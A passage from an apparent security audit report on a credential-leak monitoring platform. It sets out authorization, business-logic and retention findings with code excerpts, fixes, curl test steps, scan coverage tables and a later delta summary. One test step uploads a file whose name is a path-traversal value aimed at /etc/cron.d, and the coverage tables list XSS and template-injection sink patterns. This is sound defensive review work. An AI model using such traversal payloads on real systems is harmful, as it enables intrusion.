  # Confirm path traversal in the filename does not escape the artifact dir:
  curl -sS -X POST http://localhost:8000/api/v1/uploads/oathnet-html \
    -H "Authorization: Bearer $ANALYST_JWT" \
    -F 'file=@/tmp/x.html;filename=../../../../etc/cron.d/pwn'
  # then verify only /var/lib/dwmon/artifacts/<sha256[:16]>_pwn.enc was created (no file outside the dir)

  # Confirm no execution/serving path exists:
  curl -sS -o /dev/null -w '%{http_code}\n' http://localhost:8000/artifacts/<name>.enc   # expect 404
  curl -sS -o /dev/null -w '%{http_code}\n' http://localhost:3000/artifacts/<name>.enc   # expect 404 (SPA fallback)
  ```

---

##### Upload OathNet HTML — Analyst-level endpoint performs Admin-only source creation — Missing Auth ⚠ Likely Vulnerable

- **Source scan**: Authorization scan
- **Classification**: Likely Vulnerable
- **Endpoint / File**: `POST /api/v1/uploads/oathnet-html` — `backend/app/api/pipeline_routers.py:345-381`
- **Severity rationale**: Low. The practical impact is limited — the name, kind, queue, and config are fixed constants, not attacker-controlled, and the `0 0 31 2 *` cron never fires — so this is a boundary-consistency defect rather than an escalation to arbitrary source creation. It is retained because a non-Admin can durably add a row to the Admin-owned `sources` table and trigger a full live pipeline run (`dry_run=False`) that ingests credentials and publishes to Redis Streams and any configured webhook.
- **Issue**: Incomplete authorization. The route correctly requires `require_roles(Role.ADMIN, Role.ANALYST, scope="findings:write")`, but the handler body performs an Admin-only action — creating a `Source` row — under an Analyst-level guard. `POST /api/v1/sources` is `require_roles(Role.ADMIN, scope="admin")`, establishing sources as an Admin-managed resource (`sast/architecture.md` Privilege Levels: Admin has "source administration").
- **Impact**: Lines 354-370 of the handler call `src_repo.create(Source(name="manual-upload", kind=..., queue="fast", enabled=True, cron_expr="0 0 31 2 *", ...))` and `session.flush()` whenever the `manual-upload` source is absent, so an Analyst's first upload provisions a new persistent source row that the Admin boundary was designed to gate. The created row is `enabled=True`, which means the scheduler evaluates its cron every 60 seconds (`backend/app/workers/scheduler.py`). The practical impact is limited — the name, kind, queue, and config are fixed constants, not attacker-controlled, and the `0 0 31 2 *` cron never fires — so this is a boundary-consistency defect rather than an escalation to arbitrary source creation. It does, however, mean a non-Admin can durably add a row to the Admin-owned `sources` table and trigger a full live pipeline run (`dry_run=False`, line 378) that ingests credentials and publishes to Redis Streams and any configured webhook.
- **Proof**:
  ```python
  @pipeline_router.post("/uploads/oathnet-html", response_model=PipelineRunOut)
  async def upload_oathnet_html(
      request: Request,
      file: UploadFile = File(...),
      _user: User = Depends(require_roles(Role.ADMIN, Role.ANALYST, scope="findings:write")),  # Analyst allowed
      ...
  ) -> PipelineRunOut:
      src_repo = SqlAlchemySourceRepository(session)
      src = await src_repo.get_by_name("manual-upload")
      if src is None:
          src = await src_repo.create(          # <-- Admin-only action performed by an Analyst
              Source(name="manual-upload", kind=SourceKind.MANUAL_UPLOAD.value,
                     queue="fast", enabled=True, cron_expr="0 0 31 2 *",
                     catch_up=False, config={}, checkpoint={}, quota_state={})
          )
          await session.flush()
      ...
      run = await runner.run_source(src.id, trigger="manual", dry_run=False, ...)
  ```
  Versus the guarded source-creation route:
  ```python
  @pipeline_router.post("/sources", response_model=SourceOut, status_code=status.HTTP_201_CREATED)
  async def create_source(
      body: SourceCreateRequest,
      _user: User = Depends(require_roles(Role.ADMIN, scope="admin")),   # Admin only
  ```
- **Remediation**: Provision the `manual-upload` source via an Alembic data migration or a startup seed so the handler only ever *looks up* an existing row and returns `404`/`503` if it is missing. If the auto-create behaviour must stay, gate the `src_repo.create(...)` branch behind an explicit Admin check, or document that Analyst-level `findings:write` intentionally includes provisioning this one fixed source.
- **Dynamic Test**:
  ```
  # Precondition: delete the 'manual-upload' source (or use a fresh database).
  # 1. Log in as an analyst
  TOKEN=$(curl -s -X POST http://localhost:8000/api/v1/auth/login \
    -H 'Content-Type: application/json' \
    -d '{"username":"<ANALYST>","password":"<ANALYST_PASSWORD>"}' | jq -r .access_token)

  # 2. Upload a minimal ULP file as the analyst
  printf 'https://identity.example.com:alice@example.com:SyntheticPw1!\n' > /tmp/ulp.txt
  curl -s -X POST http://localhost:8000/api/v1/uploads/oathnet-html \
    -H "Authorization: Bearer $TOKEN" -F 'file=@/tmp/ulp.txt'

  # 3. Confirm the Admin-owned source now exists
  curl -s http://localhost:8000/api/v1/sources -H "Authorization: Bearer $TOKEN" \
    | jq '.[] | select(.name=="manual-upload")'
  # EXPECTED (secure): the 'manual-upload' source already exists (seeded), or 403/503 for the analyst
  # OBSERVED (vulnerable): a new 'manual-upload' source row is created by a non-Admin
  ```

---

##### Source-kind enum and collector registry disagree — Business Logic

- **Source scan**: Business logic scan
- **Classification**: Vulnerable
- **Endpoint / File**: `backend/app/domain/enums.py:40-45`; `backend/app/workers/tasks.py:33-39`; `backend/app/api/pipeline_routers.py:44-51,111,187-197,229-262`; `backend/app/cli.py:132-151`; `frontend/src/pages/SourcesPage.tsx:43-49,343,372-376` — `POST /api/v1/sources`, `POST /api/v1/sources/{id}/run`, `POST /api/v1/sources/{id}/test`
- **Severity rationale**: Low. No confidentiality or privilege boundary is crossed, but the Secretline collector — the platform's second most important collector — cannot be created or reconfigured through the admin UI at all, so its `base_url`, `max_bytes`, `rg_pattern`, and delays are only settable by editing the database or re-running the CLI. This weakens the audit story: scope-relevant collector parameters for Secretline cannot be changed through the audited Settings/Sources path.
- **Business Rule Violated**: The set of source kinds creatable through the API must match the set of collectors registered in the worker registry. A source that can be created but can never run is a configuration trap; a collector that exists but cannot be configured through the API is an unusable feature.
- **Issue**: The two vocabularies are disjoint in both directions:
  - `SourceKind` = `{telegram_channel, telegram_bot, web_bs4, rest_api, manual_upload}`. It has **no `secretline` member**.
  - `build_default_registry()` registers `{web_bs4, manual_upload, secretline, telegram_channel}`. It has **no `rest_api` and no `telegram_bot`**.
  - Because `SourceCreateRequest.kind` is typed `SourceKind`, `POST /sources` with `kind="secretline"` is rejected with 422 — the Secretline collector is unreachable through the API and the UI, even though `dwmon import-checkpoints` seeds `secretline-free` sources directly through the ORM, bypassing the enum.
  - Conversely, `rest_api` and `telegram_bot` are creatable. `SourceOut.kind` is a plain `str`, so the mismatch is invisible on read. `POST /sources/{id}/run` calls `self._registry.get(source.kind)`, which raises `KeyError`. `KeyError` is a subclass of `LookupError`, so the route's `except LookupError` converts it to a 404 with `detail="Unsupported collector kind: 'rest_api'"` — a misleading status for a configuration error. The UI hides `telegram_bot` from the "New source" dialog and disables its `Run` button, but `rest_api` is fully exposed: creatable in the dialog and runnable (to a 404) from the list.
- **Impact**: An admin following the UI can create a `rest_api` source, configure it, enable it, and assign it a cron — and it will never collect anything. The scheduler will enqueue it (it is not `manual_upload`, so `tick_once` does not skip it), `run_source_job` will raise `KeyError`, and the run will fail every time with no findings and no collector output. The `telegram_bot` case is masked by the client-side `Run` disable, but the source can still be created via the API and will be enqueued by the scheduler identically.
- **Proof**:
  ```python
  # backend/app/domain/enums.py:40-45 — no secretline member
  class SourceKind(StrEnum):
      TELEGRAM_CHANNEL = "telegram_channel"
      TELEGRAM_BOT = "telegram_bot"
      WEB_BS4 = "web_bs4"
      REST_API = "rest_api"
      MANUAL_UPLOAD = "manual_upload"
  ```
  ```python
  # backend/app/workers/tasks.py:33-39 — no rest_api, no telegram_bot
  def build_default_registry() -> CollectorRegistry:
      reg = CollectorRegistry()
      reg.register(WebBs4Collector())          # web_bs4
      reg.register(ManualUploadCollector())    # manual_upload
      reg.register(SecretlineCollector())      # secretline  <- not in SourceKind
      reg.register(TelegramChannelCollector()) # telegram_channel
      return reg
  ```
  ```python
  # backend/app/api/pipeline_routers.py:46 — the enum gates creation
  class SourceCreateRequest(BaseModel):
      name: str = Field(min_length=1, max_length=128)
      kind: SourceKind                          # secretline -> 422
  ```
  ```python
  # backend/app/pipeline/runner.py:111 — KeyError (a LookupError) on unrunnable kinds
  plugin = self._registry.get(source.kind)
  # backend/app/api/pipeline_routers.py:256-261 — converted to a misleading 404
  except LookupError as exc:
      raise HTTPException(status_code=status.HTTP_404_NOT_FOUND, detail=str(exc)) from exc
  ```
  ```python
  # backend/app/cli.py:132-151 — the CLI bypasses the enum entirely
  src = Source(name="secretline-free", kind="secretline", queue="fast", enabled=True,
               cron_expr="0 5 * * *", catch_up=True,
               config={"base_url": "https://secretline.top"},
               checkpoint=checkpoint, quota_state={})
  ```
  ```tsx
  // frontend/src/pages/SourcesPage.tsx:372-376 — telegram_bot hidden, rest_api exposed
  data={SOURCE_KINDS.filter((k) => k !== "manual_upload" && k !== "telegram_bot").map((k) => ({
    value: k, label: SOURCE_KIND_LABELS[k] ?? k,
  }))}
  // frontend/src/pages/SourcesPage.tsx:343 — Run disabled for telegram_bot only
  disabled={src.kind === "telegram_bot"}
  ```
  `backend/app/workers/scheduler.py:71-72` skips only `SourceKind.MANUAL_UPLOAD`, so `rest_api` and `telegram_bot` sources are enqueued on schedule and fail every time.
- **Remediation**: Reconcile the two vocabularies. Add `SECRETLINE = "secretline"` to `SourceKind` (or rename the collector's `kind` to `rest_api` and update the CLI), and either implement a `telegram_bot` collector or remove `TELEGRAM_BOT` and `REST_API` from the enum and from `SOURCE_KINDS` in the UI. Add a startup assertion in `create_app`/`startup` that `set(SourceKind) - {"telegram_bot"} ⊆ registry.list_kinds()` so the two can never drift again. In `PipelineRunner`, raise a distinct `UnsupportedSourceKindError` mapped to 422 (not 404) so operators see a configuration error rather than a missing resource. In `tick_once`, skip sources whose kind has no registered collector and emit a single notification instead of enqueueing a job that will always fail.
- **Dynamic Test**:
  ```
  1. Confirm a secretline source cannot be created through the API:
       curl -sS -X POST http://localhost:8000/api/v1/sources \
         -H "Authorization: Bearer $ADMIN_TOKEN" -H "Content-Type: application/json" \
         -d '{"name":"sl-probe","kind":"secretline","queue":"fast",\
              "config":{"base_url":"https://secretline.top"}}' -i | head -1
     Expected (vulnerable): HTTP 422 — "secretline" is not a valid SourceKind.
  2. Confirm the collector IS registered in the running worker:
       docker compose exec worker-fast python -c \
         "from app.workers.tasks import build_default_registry; print(build_default_registry().list_kinds())"
     Expected (vulnerable): ['manual_upload', 'secretline', 'telegram_channel', 'web_bs4']
  3. Confirm a CLI-seeded secretline source exists and is not editable by kind:
       docker compose exec postgres psql -U dwmon -d dwmon -c "SELECT name, kind FROM sources;"
     Expected: a row with kind='secretline' created by import-checkpoints.
  4. Confirm rest_api is creatable but unrunnable:
       SRC=$(curl -sS -X POST http://localhost:8000/api/v1/sources \
         -H "Authorization: Bearer $ADMIN_TOKEN" -H "Content-Type: application/json" \
         -d '{"name":"rest-probe","kind":"rest_api","queue":"fast","enabled":true,\
              "cron_expr":"0 5 * * *","config":{"base_url":"https://api.example.invalid"}}' | jq -r .id)
       curl -sS -X POST "http://localhost:8000/api/v1/sources/$SRC/run" \
         -H "Authorization: Bearer $ADMIN_TOKEN" -i | head -1
     Expected (vulnerable): HTTP 404 with detail "Unsupported collector kind: 'rest_api'"
  5. Confirm the scheduler enqueues it anyway (it is not manual_upload):
       docker compose logs scheduler | grep -i "rest-probe"
     Expected (vulnerable): "Enqueued source=rest-probe".
  6. Confirm the UI offers rest_api in the "New source" dialog (only telegram_bot is filtered).
  7. Confirm telegram_bot is creatable via the API despite the UI filter:
       curl -sS -X POST http://localhost:8000/api/v1/sources \
         -H "Authorization: Bearer $ADMIN_TOKEN" -H "Content-Type: application/json" \
         -d '{"name":"bot-probe","kind":"telegram_bot","queue":"fast","enabled":true}' -i | head -1
     Expected (vulnerable): HTTP 201 — the client-side filter is not a server-side control.
  ```

---

##### Artifact retention collides on content hash and does not react to policy changes — Business Logic ⚠ Likely Vulnerable

- **Source scan**: Business logic scan
- **Classification**: Likely Vulnerable
- **Endpoint / File**: `backend/app/services/retention_service.py:30-87`; `backend/app/workers/tasks.py:86-94,101-108`; `backend/app/services/reclassify_service.py:66-82`; `backend/app/repositories/sqlalchemy.py:302-310` — `POST /api/v1/uploads/oathnet-html`, `POST /api/v1/sources/{id}/run`, `PATCH /api/v1/settings`, ARQ cron `purge_expired_artifacts_job`
- **Severity rationale**: Low. The 64-bit prefix collision is astronomically unlikely by chance, but the realistic trigger — identical content producing a shared storage path — is *reliably* reproducible (re-uploading the same OathNet HTML twice, or two Telegram runs retaining the same archive), so the premature-deletion consequence is deterministic rather than probabilistic. Severity is bounded because there is no artifact-download API endpoint (`read_retained` is not exposed through any router), so the impact today is orphaned metadata rows pointing at missing files rather than a data leak. It is classified Likely rather than confirmed because the user-visible impact requires an artifact-read surface that does not currently exist.
- **Business Rule Violated**: Retained artifacts must be uniquely addressable and must honour the current retention policy. A retained artifact must remain readable until its own expiry, and a policy change must apply to artifacts already stored.
- **Issue**: Three gaps in the retention lifecycle:
  1. **Content-addressed filename collision.** `retain_if_small` writes to `self._dir / f"{digest[:16]}_{safe_name}.enc"`. The 16-hex-character prefix is 64 bits of SHA-256, and `safe_name` is derived from the (sanitised) upload filename. Two distinct artifacts with the same content produce the same path, and two distinct artifacts whose digests share a 64-bit prefix and whose sanitised filenames match produce the same path — the second `write_bytes` silently overwrites the first. Because both rows then point at one file, `purge_expired` unlinking the earlier row's `storage_path` deletes the file the later, still-unexpired row references. `read_retained` then raises `FileNotFoundError` (or returns another artifact's plaintext).
  2. **Policy changes are not retroactive.** `expires_at` is computed once at write time from `rule.artifact_retention_ttl_days`. Lowering the TTL in Settings does not shorten existing artifacts' `expires_at`, and raising `artifact_retention_max_mb` does not re-evaluate artifacts that were recorded as `purged_at` immediately (their bytes are already gone, so this is unavoidable, but the UI gives no indication). The audit diff records the setting change while the stored data is unaffected.
  3. **Purge runs only on one worker, on a schedule, with no startup pass.** `purge_expired_artifacts_job` is registered only in `FastWorkerSettings.cron_jobs` at `hour=4, minute=0`. There is no purge on worker startup, no purge on `worker-heavy` (which retains artifacts for heavy Telegram runs), and no catch-up if the fast worker was down at 04:00. `list_expired` correctly filters `purged_at IS NULL AND expires_at <= now`, so a missed window is recoverable — but only at the next 04:00.
- **Impact**: The premature-deletion consequence is deterministic for identical content rather than probabilistic, and the resulting state is two `artifacts` rows where one points at a `storage_path` that no longer exists while `purged_at` remains `NULL`. The retroactive-policy gap is a genuine compliance concern for a platform whose AGENTS.md mandates TTL-bounded retention of raw artifacts, and the single-worker purge is an availability dependency. Impact is bounded today because no artifact-read endpoint exists, so the observable effect is orphaned metadata rather than a data leak.
- **Proof**:
  ```python
  # backend/app/services/retention_service.py:48-58 — content-addressed path, shared by identical content
  if size_bytes <= max_bytes:
      self._dir.mkdir(parents=True, exist_ok=True)
      os.chmod(self._dir, 0o700)
      target = self._dir / f"{digest[:16]}_{safe_name}.enc"   # not unique per artifact row
      target.write_bytes(self._cipher.encrypt_bytes(content))
      os.chmod(target, 0o600)
      storage_path = str(target)
      expires_at = now + timedelta(days=ttl_days)            # fixed at write time
  else:
      purged_at = now
  ```
  ```python
  # backend/app/services/retention_service.py:76-87 — purge unlinks a possibly-shared path
  async def purge_expired(self, now: datetime | None = None) -> int:
      ts = now or datetime.now(UTC)
      expired = await self._artifacts.list_expired(ts)
      purged_count = 0
      for art in expired:
          if art.storage_path:
              Path(art.storage_path).unlink(missing_ok=True)   # deletes the shared file
          art.purged_at = ts
          purged_count += 1
      ...
  ```
  ```python
  # backend/app/services/retention_service.py:71-74 — no reference counting, no existence check
  def read_retained(self, artifact: Artifact) -> bytes:
      if not artifact.storage_path:
          raise FileNotFoundError("Artifact has no retained storage path")
      return self._cipher.decrypt_bytes(Path(artifact.storage_path).read_bytes())
  ```
  ```python
  # backend/app/workers/tasks.py:101-108 — purge only on worker-fast, only at 04:00
  class FastWorkerSettings:
      queue_name = "dwmon:fast"
      functions = [run_source_job, purge_expired_artifacts_job]
      cron_jobs = [cron(purge_expired_artifacts_job, hour=4, minute=0)]
      ...
  class HeavyWorkerSettings:
      queue_name = "dwmon:heavy"
      functions = [run_source_job]                          # no purge job
  ```
  ```python
  # backend/app/services/reclassify_service.py:73-82 — TTL change does not touch existing rows
  if artifact_retention_ttl_days is not None and artifact_retention_ttl_days != rule.artifact_retention_ttl_days:
      diff["artifact_retention_ttl_days"] = {"from": ..., "to": ...}
      rule.artifact_retention_ttl_days = artifact_retention_ttl_days   # no UPDATE artifacts
  ```
  `SqlAlchemyArtifactRepository.list_expired` (lines 302-310) selects only rows with `purged_at IS NULL`, so a row whose file was deleted by a sibling row's purge remains `purged_at IS NULL` with a dangling `storage_path`.
- **Remediation**: Make the storage path unique per artifact row rather than per content hash — e.g. `f"{artifact_id}_{safe_name}.enc"` or include the full SHA-256 plus a UUID — so two rows never share a file. If content-addressed storage is desired for deduplication, add a reference count and only unlink when it reaches zero. Shorten `expires_at` on existing rows when the TTL is lowered (`UPDATE artifacts SET expires_at = created_at + interval ':ttl days' WHERE purged_at IS NULL`), and record the recomputation in the audit diff. Register `purge_expired_artifacts_job` on both workers or move it to the scheduler, and run a purge pass in `startup` to cover missed windows. Add a consistency check that flags rows whose `storage_path` no longer exists.
- **Dynamic Test**:
  ```
  --- Trigger A: identical content shares one file, and expiry deletes it early ---
  1. Upload the same OathNet HTML twice (identical bytes):
       curl -sS -X POST http://localhost:8000/api/v1/uploads/oathnet-html \
         -H "Authorization: Bearer $ANALYST_TOKEN" -F "file=@sample.html" > /dev/null
       curl -sS -X POST http://localhost:8000/api/v1/uploads/oathnet-html \
         -H "Authorization: Bearer $ANALYST_TOKEN" -F "file=@sample.html" > /dev/null
  2. Confirm two artifact rows point at one path:
       docker compose exec postgres psql -U dwmon -d dwmon \
         -c "SELECT id, storage_path, expires_at, purged_at FROM artifacts ORDER BY created_at;"
     Expected (vulnerable): two rows, identical storage_path, different expires_at,
     both purged_at NULL.
  3. Force the earlier row to expire:
       docker compose exec postgres psql -U dwmon -d dwmon \
         -c "UPDATE artifacts SET expires_at = now() - interval '1 day' \
             WHERE id = (SELECT id FROM artifacts ORDER BY created_at LIMIT 1);"
  4. Run the purge (or trigger via the 04:00 cron).
  5. Confirm the file is gone while the second row is still unexpired:
       docker compose exec worker-fast ls -l /var/lib/dwmon/artifacts/
       docker compose exec postgres psql -U dwmon -d dwmon \
         -c "SELECT id, storage_path, expires_at, purged_at FROM artifacts ORDER BY created_at;"
     Expected (vulnerable): the .enc file is deleted; the second row still has
     purged_at NULL and a storage_path that no longer exists.

  --- Trigger B: TTL reduction is not retroactive ---
  6. Note an existing artifact's expires_at (from step 2).
  7. Lower the TTL to 1 day:
       curl -sS -X PATCH http://localhost:8000/api/v1/settings \
         -H "Authorization: Bearer $ADMIN_TOKEN" -H "Content-Type: application/json" \
         -d '{"artifact_retention_ttl_days":1}' | jq .artifact_retention_ttl_days
  8. Re-read the artifact row:
       docker compose exec postgres psql -U dwmon -d dwmon \
         -c "SELECT id, created_at, expires_at FROM artifacts;"
     Expected (vulnerable): expires_at is unchanged.

  --- Trigger C: purge depends on worker-fast being up at 04:00 ---
  9. Stop worker-fast across the 04:00 UTC boundary and confirm expired artifacts
     are not purged:
       docker compose stop worker-fast
       docker compose exec postgres psql -U dwmon -d dwmon \
         -c "SELECT count(*) FROM artifacts WHERE purged_at IS NULL AND expires_at < now();"
     Expected (vulnerable): a non-zero count — no other process performs the purge.
  10. Control: confirm worker-heavy has no purge job registered:
       docker compose exec worker-heavy python -c \
         "from app.workers.tasks import HeavyWorkerSettings; print(HeavyWorkerSettings.cron_jobs)"
     Expected (vulnerable): no cron_jobs attribute / empty.
  ```

---

### Scan coverage

| Scan | Status | Confirmed findings | Not vulnerable | Manual review |
|------|--------|--------------------|----------------|---------------|
| IDOR | Completed | 6 (1 Vulnerable + 5 Likely Vulnerable) | 14 | 1 |
| SQLi | Completed | **0** | 5 | 0 |
| SSRF | Completed | 4 (3 Vulnerable + 1 Likely Vulnerable) | 2 | 0 |
| XSS | Completed | **0** | 6 | 0 |
| RCE | Completed | 3 (0 Vulnerable + 3 Likely Vulnerable) | 4 | 0 |
| XXE | Completed | **0** | 5 | 0 |
| File Upload | Completed | 1 (0 Vulnerable + 1 Likely Vulnerable) | 0 | 0 |
| Path Traversal | Completed | 1 (1 Vulnerable) | 10 | 3 |
| SSTI | Completed | **0** | 0 (no template engine present) | 0 |
| JWT | Completed | 3 (2 Vulnerable + 1 Likely Vulnerable) | 3 | 0 |
| Missing Auth | Completed | 9 (1 Vulnerable + 8 Likely Vulnerable) | 29 endpoint assessments | 6 |
| Business Logic | Completed | 20 (17 Exploitable + 3 Likely Exploitable) | 0 | 0 |
| GraphQL injection | Completed | **0** | 0 (no GraphQL technology present) | 0 |

The thirteen scans produced 47 entries marked `[VULNERABLE]`, `[LIKELY VULNERABLE]`, `[EXPLOITABLE]` or `[LIKELY EXPLOITABLE]`. After deduplication, 35 findings remained. The tracker covers the 10 `[NEEDS MANUAL REVIEW]` entries separately.

#### Scans with no confirmed findings

| Scan | Coverage | Reason for closing without a finding |
|---|---|---|
| **SSTI** | All server-side template rendering sites (Jinja2/Django `render_template_string`, `mark_safe`, `Markup(`, `\|safe`, `autoescape`, `template.HTML/JS/URL`, `@Html.Raw`, `v-html`, `bypassSecurityTrust*`). | The backend has **no template engine** and constructs no HTML; all responses are `application/json`, `text/csv`, XLSX, or `text/event-stream`. The frontend renders exclusively through React JSX text children. No dynamic-string template rendering exists anywhere in the repository. |
| **GraphQL injection** | Python GraphQL libraries (strawberry-graphql, graphene, ariadne, sangria, gql) in `pyproject.toml`/`uv.lock`; JS/TS packages (`graphql`, `@apollo/*`, `graphql-yoga`, `mercurius`, `graphql-tag`); schema artifacts (`*.graphql`, `*.graphqls`, `*.gql`); `/graphql` route mounts; operation-document assembly (template literals, f-strings, `.format()`, `+` concatenation, `execute()`, `gql` tag, `operationName`/`persistedQuery`/introspection); dynamic persisted-query ID lookups; Phase 4/5 AI and MCP contracts. | `dwmon` exposes a FastAPI REST/OpenAPI 3.1 API (`/api/v1/*`) consumed by an `openapi-fetch` React client. There is **no GraphQL server, client, schema, gateway, or downstream GraphQL request construction** anywhere in the codebase. The only `gql` matches were a base64 `integrity` hash in `package-lock.json` and vendored third-party trees. Candidate sites analysed: 0. |
| **SQLi** | 5 query-construction sites where a non-literal value or identifier participates — all in `backend/app/repositories/sqlalchemy.py` (accounts `LIKE` search, findings `ILIKE` domain filter, findings `LIKE` username filter, accounts dynamic `ORDER BY`, findings dynamic `ORDER BY`). Also migrations, aggregation endpoints, all services, pipeline/workers/CLI, legacy CSV import, frontend, and a second-order review of values read back from PostgreSQL. | Every database operation uses SQLAlchemy 2 async Core/ORM expressions with bound parameters. There is **no raw SQL anywhere in application code**: no `sqlalchemy.text()`, no `exec_driver_sql()`, no DBAPI `cursor.execute()` with a formatted string, no `literal_column`/`RawSQL`, and no f-string or `.format()` SQL fragments. The f-strings that do exist build a *Python value* used as a bind parameter, which was verified by compiling the affected statements against the PostgreSQL dialect. Dynamic `ORDER BY` is protected by two independent allowlists (Pydantic `Literal` at the API layer and a column-object dictionary in the repository). Informational note only: `%`/`_` wildcards supplied by the caller are not escaped in the LIKE patterns, which is LIKE-pattern semantics rather than injection, and is bounded by the `limit <= 500` cap and the caller's own authorization. |
| **XSS** | 6 sink sites — 2 blob-URL download helpers (`frontend/src/api/client.ts:85-104`, `frontend/src/pages/RunDetailPage.tsx:90-100`), the SSE run-log `<pre>` render, the checkbox `indeterminate` ref assignment, Mantine `dangerouslySetInnerHTML` CSS-variable emission, and React Router `<Link to={...}>` dynamic paths. Server-side: zero matches for `HTMLResponse`, `PlainTextResponse`, `mark_safe`, `Markup(`, `render_template_string`, `StaticFiles`, `FileResponse`, or HTML string concatenation. Client-side: zero matches for `dangerouslySetInnerHTML`, `innerHTML`, `document.write`, `insertAdjacentHTML`, `eval(`, `new Function(`, `v-html`, jQuery `.html()`, `postMessage` listeners, `location.search`/`location.hash` reads, `<img>`/`<iframe>`/`srcDoc`, or Markdown/HTML rendering libraries. | The architecture is structurally resistant to XSS: the backend is a pure JSON API with no server-side HTML rendering layer, and the frontend is React 19 with no HTML-injection sink in application code. All attacker-influenceable data (usernames, domains, source URLs, breach names, admin notes, audit diffs, run log excerpts, dry-run samples, notification titles/bodies) renders exclusively as React text children, which React escapes by default. `source_url` is rendered as **text, not as an `<a href>`**, which eliminates the `javascript:` URI vector. The only `dangerouslySetInnerHTML` occurrences are inside `@mantine/core` library internals, fed exclusively by literal style values. Five defense-in-depth observations were recorded (no CSP anywhere; no `X-Content-Type-Options: nosniff`; SSE frame injection — a log-integrity issue, not XSS; JWT in `localStorage`; unauthenticated FastAPI docs — the last two are carried into this report as findings #18 and #31). |
| **XXE** | 5 markup/XML parsing sites — 4 `BeautifulSoup(markup, "lxml")` calls (`manual_upload.py:31`, `web_bs4.py:61`, `secretline.py:53`, `secretline.py:67`) and the `openpyxl` XLSX path (`export_service.py:4-5,61-118`). Also searched for `xml.etree`, `ElementTree`, `minidom`, `xml.sax`, `xmltodict`, `defusedxml`, `lxml.etree`, `etree.parse`/`fromstring`/`XMLParser`/`iterparse`/`objectify`, and Node `DOMParser`/`parseFromString`/`xml2js`/`libxmljs`/`sax`. | The codebase contains no XML parser that resolves external entities. The four `BeautifulSoup(..., "lxml")` calls resolve to **lxml's HTML parser** (`LXMLTreeBuilder`, `is_xml = False`), not `lxml.etree.XMLParser`; the XML tree builder is only selected by the `lxml-xml`/`xml` features, which are not used anywhere. `lxml.etree.HTMLParser` accepts no `resolve_entities` or `load_dtd` argument at all, `no_network` defaults to `True`, and libxml2's `htmlParseDocument` does not process `<!ENTITY ... SYSTEM ...>` declarations from a DOCTYPE internal subset — so `file://`/`http://` external entities are never fetched and there is no Billion-Laughs amplification path. `bs4`'s `prepare_markup`/`UnicodeDammit` handling does not switch builders for `<?xml ...?>`-prefixed input. `openpyxl` is **write-only** in production (`openpyxl.load_workbook()` appears only in tests, against bytes the application generated itself). Hardening recommendations were recorded: use `defusedxml` for any future untrusted-XML parse path, and pin/assert the parser choice so a refactor cannot silently switch to `lxml-xml`. |

#### Recurring causes and gaps in controls

1. **Committed configuration defaults with no startup guard.** `DWMON_JWT_SECRET` (Critical, finding #1) and `DWMON_ENCRYPTION_KEY` (High, finding #11) both fall back to committed values in `backend/app/config.py` and `docker-compose.yml`, and `env_file` is declared `required: false`. Both services therefore boot successfully with insecure or unrecoverable key material. A single startup assertion validating both secrets (rejecting the known defaults, enforcing entropy, and verifying a canary decrypt) would close the two highest-impact findings in the assessment.
2. **Read boundary weaker than write boundary.** `GET /api/v1/sources` (finding #4), `GET /api/v1/settings` (finding #16), and `GET /api/v1/runs/{id}/stages|logs` (finding #17) require only `get_current_user` while their write counterparts require `require_roles(Role.ADMIN, scope="admin")`. `GET /api/v1/notifications/{id}/read` (finding #20) is the only write route in the application with no role gate at all.
3. **Unvalidated `sources.config` / `output_settings` as a single root cause.** `_validate_source_config` (`pipeline_routers.py:36-41`) checks exactly one key, and `ScopeSettingsUpdateRequest.output_settings` (`schemas.py:154`) is an unconstrained `dict[str, Any]`. This single gap is the taint origin for findings #2 (RCE), #6/#8/#9/#10 (SSRF), #7 (path traversal), #25/#26 (scheduling), and the admin-configured-filesystem-roots manual-review item. Centralising destination, path, and pattern validation at the write boundary would close five findings at once.
4. **Audit-trail gaps defeat the AGENTS.md §1 attribution requirement.** Bulk plaintext export (finding #3), manual upload (finding #12), notification suppression (finding #20), and source-configuration changes (noted in the IDOR scan) all mutate or disclose sensitive state without writing an `audit_events` row, while the per-finding `reveal` path does. The audit log is therefore not a reliable record of plaintext access.
5. **Missing deployment hardening.** `docker-compose.yml` publishes `8000:8000` on the host (bypassing nginx body-size limits and exposing unauthenticated `/docs`, finding #31) and defines no `internal:` networks, no egress restrictions, and no metadata-endpoint blocking — which is what turns the SSRF findings into cloud-credential exposure. No CSP or `X-Content-Type-Options: nosniff` header is set anywhere (XSS defense-in-depth observations D1/D2).

#### Remediation priority

| Priority | Findings | Rationale |
|---|---|---|
| **P0 — immediate** | #1, #11 | Both are configuration-default defects that are trivially exploitable (or silently destructive) on any deployment that has not overridden the environment, and both are fixed by a single startup assertion. |
| **P1 — next sprint** | #2, #3, #4, #5, #6, #7, #8, #9 | Direct paths to bulk plaintext-credential exfiltration, container-level code execution, or third-party secret disclosure. |
| **P2 — planned** | #10, #12, #13, #14, #15, #16, #17, #18, #19, #20 | Monitoring-coverage, detection-evasion, and triage-integrity defects. |
| **P3 — backlog** | #21–#35 | Availability, scheduling, data-quality, and boundary-consistency hardening. |

## December 11 delta

The review covered `git diff daf1257..7bef1b7` (64 commits, 137 files, ~15.4k insertions). Commit `daf1257` records the [December 4 baseline](#december-4-baseline). According to `sast/TRACKER.md`, all 35 findings and 10 manual-review items were either fixed or accepted by the owner.

Reviewers mapped the [architecture changes](./architecture.md#december-11-delta) and ran 12 detection passes in parallel. They reviewed source code without changing it and performed the three read-only runtime checks listed under "Independent verification".

The delta excludes duplicates of the 35 closed findings. Entries marked `incomplete fix of #N` or `residual of #N` identify changes that reopened an issue or left a gap in a fix.

### New findings and gaps in earlier fixes

| Severity | New | Incomplete fix / residual | Total |
|---|---:|---:|---:|
| Critical | 0 | 0 | 0 |
| High | 2 | 0 | 2 |
| Medium | 11 | 5 | 16 |
| Low | 29 | 3 | 32 |
| Informational | 4 | 0 | 4 |
| **Total** | **46** | **8** | **54** |

Closed findings reopened by the delta: **#4** (structural only), **#6/#8/#9** (SSRF guard), **#12** (upload bounds), **#17** (run-log disclosure), **#18** (revocation), **#23** (regex DoS, twice).

Reviewers found no SQL injection, XSS sink, XXE, SSTI, GraphQL issue, hardcoded secret or new cryptographic primitive. Reviewers found no missing authentication checks on the routes covered by the delta. The scripted collector’s outbound request controls held during review.

### High

#### D-01 Deterministic `sched:` job id freezes a `catch_up` source for up to 24 h when a run does not advance `checkpoint.last_run`
- Source: Business logic scan BL-01 · Severity High · Confidence High · new
